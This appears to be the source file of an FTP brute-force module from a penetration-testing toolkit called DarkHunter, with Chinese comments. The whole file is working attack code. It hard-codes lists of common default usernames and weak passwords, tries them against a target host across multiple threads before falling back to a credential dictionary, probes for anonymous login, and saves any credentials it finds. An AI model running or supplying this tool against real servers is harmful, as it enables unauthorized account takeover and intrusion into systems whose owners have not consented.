#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File : brute/ftp_brute.py
@Author : 星澄河阮
@Time : 2026/6/29
@脚本说明 :
FTP 弱口令爆破 (stdlib ftplib, 支持 --anonymous 匿名登录)

【设计要点】
1. 短连接 — 每次 login() 后立即 quit() (避免连接悬挂)
2. 走 stdlib ftplib (Python 3.8+ / 3.12 仍保留), 无外部依赖
3. --anonymous 走 FTP().login("anonymous", "anonymous@") 跳过用户字典
4. 4 件套:落盘 save_result + mask_credential / -v opt-in / --quiet / --no-color

【典型使用】
  python ftp_brute.py -H 192.168.88.130 -U users.txt -PASS passwd.txt
  python ftp_brute.py -H 192.168.88.130 --anonymous
  python ftp_brute.py -H 192.168.88.130 -t 5 --delay 0.2 --output found.txt
"""

from __future__ import annotations

import argparse
import logging
import os
import sys
from pathlib import Path

from tools.dict_loader import load_lines
from tools.brute_runner import run_brute
from tools.result_writer import mask_credential, save_result
from tools.login_result import LoginStatus
from setting.color import env_disables_color
from brute.tools.ftp_utils import try_ftp_login

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100  # 与 mysql/redis/ssh/snmp 对齐


# 优先级用户 (8 条 — 内网 FTP 常见)
PRIORITY_USERS = (
    'admin',         # 管理后台
    'root',          # Linux root 跑 vsftpd
    'ftp',           # vsftpd 默认匿名 + ftp 系统账户
    'ftpuser',       # 内网常见 ftpuser / ftpuser
    'anonymous',     # 匿名 (priority 列方便 --anonymous fallback)
    'test',          # 测试账户
    'user',          # 通用账户
    'guest',         # 通用访客
)
# 优先级密码 (12 条 — Top 弱口令 + 厂商默认)
PRIORITY_PASSES = (
    '',             # 空密码 (部分老 vsftpd 允许)
    'admin',
    'root',
    'ftp',
    'ftpuser',
    'password',
    '123456',
    '12345',
    'test',
    'changeme',
    'qwerty',
    'abc123',
)


def _load_user_pass_tsv(path):
    """加载 user<TAB>pass 形式的 TSV 字典

    agent-C 范围禁止改 tools/dict_loader.py, 故在 CLI 内自实现
    (与 dict_loader.load_user_pass_tsv 行为一致 — 主 Agent 整合阶段会下沉)

    :param path: 字典文件路径
    :return: list of (user, password) tuples
    """
    p = Path(path)
    if not p.is_file():
        logger.error(f"文件不存在: {p}")
        return []
    try:
        raw = p.read_text(encoding="utf-8-sig", errors="replace")
    except OSError as e:
        logger.error(f"读取失败: {e}")
        return []

    out = []
    seen = set()
    for ln in raw.splitlines():
        ln = ln.strip()
        if not ln or ln.startswith("#"):
            continue
        # 支持 tab 或 4+ 空格分隔 (win\notepad 默认 tab)
        if "\t" in ln:
            parts = ln.split("\t", 1)
        else:
            parts = ln.split(None, 1)
        if len(parts) != 2:
            continue
        u, p = parts[0].strip(), parts[1].strip()
        if not u:
            continue
        # 空密码合法 (vsftpd 允许空), 保留
        key = (u, p)
        if key in seen:
            continue
        seen.add(key)
        out.append(key)
    return out


def _ensure_stderr_handler() -> None:
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler"""
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args) -> None:
    """三档日志级别: --quiet / --verbose / 默认 WARNING"""
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def _validate_runtime_args(args):
    """startup 参数校验 (与 scan/redis 对齐)"""
    if args.threads < 1:
        logger.error(f"--threads 必须 >= 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 >= 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 >= 1, 实际 {args.max_errors}")
        sys.exit(2)
    if not (1 <= args.port <= 65535):
        logger.error(f"--port 必须在 1-65535 之间, 实际 {args.port}")
        sys.exit(2)


def _validate_output_path(path):
    """--output 父目录 pre-check"""
    if path is None:
        return
    parent = Path(path).parent
    if str(parent) and not parent.is_dir():
        logger.error(f"--output 父目录不存在: {parent}")
        sys.exit(2)


def scan_target(host, port, creds, threads=10, timeout=5, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, quiet=False):
    """多线程 FTP 爆破, 返 [(user, password), ...]

    creds 是 list[(user, password)] tuples, 由 CLI 层负责
    优先级排序 (PRIORITY_USERS + PRIORITY_PASSES 笛卡尔积优先).
    """
    if not creds:
        return []

    # 笛卡尔积优先级: priority 用户 × priority 密码, 然后非 priority 对
    priority_creds = []
    for u in PRIORITY_USERS:
        for p in PRIORITY_PASSES:
            priority_creds.append((u, p))
    # 去重保留 priority 之外的 dict creds
    priority_set = set(priority_creds)
    remaining = [c for c in creds if c not in priority_set]
    ordered = priority_creds + remaining

    tasks = [(host, port, user, pwd, timeout, delay)
             for user, pwd in ordered]

    ret = run_brute(
        try_login=try_ftp_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors,
        host_port_label=f"{host}:{port}",
        suppress_print=quiet,
    )
    return [(t[2], t[3]) for t in ret["found"]]


def scan_anonymous(host, port, threads=10, timeout=5, max_errors=MAX_ERRORS_DEFAULT,
                   quiet=False):
    """匿名登录探测, 单 credential 任务"""
    # 单任务, threads 实际上没用, 但走 run_brute 保持主循环一致
    tasks = [(host, port, "anonymous", "anonymous@", timeout, 0)]

    def _bound(host, port, user, pwd, timeout, delay):
        return try_ftp_login(host, port, user, pwd, timeout=timeout,
                             anonymous=True)

    ret = run_brute(
        try_login=_bound,
        tasks=tasks,
        threads=threads, max_errors=max_errors,
        host_port_label=f"{host}:{port} (anonymous)",
        suppress_print=quiet,
    )
    if ret["found"]:
        return [("anonymous", "anonymous@")]
    return []


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用)"""
    epilog = """\
典型使用示例:
  1) 默认内网:  python ftp_brute.py -H 192.168.88.130
  2) 匿名探测:  python ftp_brute.py -H 192.168.88.130 --anonymous
  3) 自定义字典: python ftp_brute.py -H 192.168.88.130 -U users.txt -PASS passwd.txt
  4) 落盘:      python ftp_brute.py -H 192.168.88.130 --output found.txt

参数 --anonymous 跳过用户字典, 直接探测 FTP().login('anonymous', 'anonymous@')
命中语义: ftplib.login() 不抛 + error_perm(530) → DENIED
"""
    parser = argparse.ArgumentParser(
        description="FTP 弱口令爆破 (stdlib ftplib, 支持 --anonymous)",
        epilog=epilog,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=21, help="FTP 端口 (默认 21)")
    parser.add_argument("-U", "--users", default="wordlists/ftp_default_creds.txt",
                        help="TSV user<TAB>pass 字典 (默认 wordlists/ftp_default_creds.txt)")
    parser.add_argument("-PASS", "--passwords", default="wordlists/ftp_default_creds.txt",
                        help="TSV 字典(同 -U, 兼容 SSH/redis 风格)")
    parser.add_argument("--anonymous", action="store_true",
                        help="跳过用户字典, 走 FTP().login('anonymous', 'anonymous@')")
    parser.add_argument("-t", "--threads", type=int, default=10, help="线程数 (默认 10)")
    parser.add_argument("--timeout", type=int, default=5, help="连接超时秒数 (默认 5)")
    parser.add_argument("--delay", type=float, default=0, help="每次尝试间隔秒数 (默认 0)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help="连续协议错误上限(默认 100)")
    parser.add_argument("-v", "--verbose", action="store_true", help="显示 INFO 进度日志")
    parser.add_argument("--quiet", action="store_true", help="完全静音")
    parser.add_argument("--no-color", action="store_true", help="禁用 ANSI 颜色")
    parser.add_argument("--output", help="结果输出文件")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    return parser


def main():
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    _set_log_level(args)
    if args.no_color or env_disables_color():
        try:
            from setting.color import set_enabled
            set_enabled(False)
        except ImportError:
            pass

    _validate_runtime_args(args)
    _validate_output_path(args.output)

    # --anonymous 路径
    if args.anonymous:
        found = scan_anonymous(
            args.host, args.port,
            threads=args.threads, timeout=args.timeout,
            max_errors=args.max_errors, quiet=args.quiet,
        )
    else:
        # 默认字典 (与 ssh/mysql 风格不同 — ftp 直接 TSV, 单文件)
        creds_path = args.users or args.passwords
        if not Path(creds_path).is_file():
            logger.error(f"凭据字典文件不存在: {creds_path}")
            sys.exit(2)
        creds = _load_user_pass_tsv(creds_path)
        if not creds:
            logger.error("凭据字典为空或解析失败")
            sys.exit(2)

        found = scan_target(
            args.host, args.port, creds,
            threads=args.threads, timeout=args.timeout,
            delay=args.delay, max_errors=args.max_errors,
            quiet=args.quiet,
        )

    if not found:
        return

    if args.output:
        try:
            for u, p in found:
                save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'ftp-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")


if __name__ == "__main__":
    main()